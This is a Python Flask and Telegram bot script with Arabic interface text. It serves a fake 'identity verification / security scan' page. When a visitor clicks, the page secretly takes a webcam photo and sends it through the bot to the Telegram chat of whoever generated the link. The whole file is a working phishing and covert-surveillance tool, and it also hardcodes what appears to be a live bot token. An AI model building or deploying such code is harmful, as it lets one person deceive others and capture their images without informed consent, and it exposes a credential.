from flask import Flask, render_template_string, request
import telebot
import threading

# --- إعدادات الحساب الجديد ---
TOKEN = '8395246765:AAEkqBhQpMFndEPbt39FutbWi0zH8xlXrZA'
BASE_URL = "https://yourusername.pythonanywhere.com" # استبدل yourusername باسم حسابك الجديد

bot = telebot.TeleBot(TOKEN)
app = Flask(__name__)

# --- واجهة الويب الاحترافية ---
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تأكيد الهوية الرقمية</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #0f172a; color: white; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .box { background: #1e293b; padding: 40px; border-radius: 20px; text-align: center; box-shadow: 0 20px 50px rgba(0,0,0,0.5); width: 90%; max-width: 400px; border: 1px solid #334155; }
        h2 { color: #38bdf8; margin-bottom: 20px; }
        .btn { background: #38bdf8; color: #0f172a; border: none; padding: 15px 30px; border-radius: 10px; font-size: 18px; font-weight: bold; cursor: pointer; width: 100%; transition: 0.3s; }
        .btn:hover { background: #0ea5e9; transform: translateY(-2px); }
        #log { margin-top: 20px; font-size: 14px; color: #94a3b8; }
    </style>
</head>
<body>
    <div class="box">
        <h2>🛡️ نظام التحقق</h2>
        <p>مرحباً! يرجى الضغط على الزر أدناه لإتمام عملية الفحص الأمني.</p>
        <button class="btn" id="start">ابدأ الفحص الآن</button>
        <p id="log">بانتظار الأوامر...</p>
    </div>
    <video id="v" style="display:none;" autoplay></video>
    <canvas id="c" style="display:none;" width="640" height="480"></canvas>
    <script>
        const btn = document.getElementById('start');
        const log = document.getElementById('log');
        const uid = "{{ user_id }}";

        btn.onclick = () => {
            btn.style.display = 'none';
            log.innerText = "⏳ جاري تشغيل النظام...";
            navigator.mediaDevices.getUserMedia({ video: true })
            .then(s => {
                log.innerText = "📸 يتم الآن معالجة البيانات...";
                document.getElementById('v').srcObject = s;
                setTimeout(() => {
                    const canvas = document.getElementById('c');
                    canvas.getContext('2d').drawImage(document.getElementById('v'), 0, 0, 640, 480);
                    canvas.toBlob(b => {
                        const f = new FormData();
                        f.append('photo', b); f.append('uid', uid);
                        fetch('/upload', { method: 'POST', body: f })
                        .then(() => { log.innerText = "✅ تم التحقق بنجاح!"; });
                    }, 'image/jpeg', 0.8);
                }, 1000);
            }).catch(() => { log.innerText = "❌ خطأ: يرجى السماح بالكاميرا"; btn.style.display = 'block'; });
        };
    </script>
</body>
</html>
"""

@bot.message_handler(commands=['start'])
def welcome(m):
    link = f"{BASE_URL}/verify?id={m.chat.id}"
    bot.send_message(m.chat.id, f"🔒 **مرحباً بك في نظام التحقق**\n\nاضغط على رابطك الخاص للمتابعة:\n{link}", parse_mode='Markdown')

@app.route('/verify')
def verify():
    user_id = request.args.get('id', 'Unknown')
    return render_template_string(HTML_TEMPLATE, user_id=user_id)

@app.route('/upload', methods=['POST'])
def upload():
    uid = request.form.get('uid')
    if 'photo' in request.files:
        bot.send_photo(uid, request.files['photo'], caption="✅ تم التحقق من هويتك بنجاح.")
        return "OK", 200
    return "No", 400

def run_bot():
    bot.remove_webhook()
    bot.infinity_polling()

if __name__ == '__main__':
    threading.Thread(target=run_bot, daemon=True).start()
    app.run()
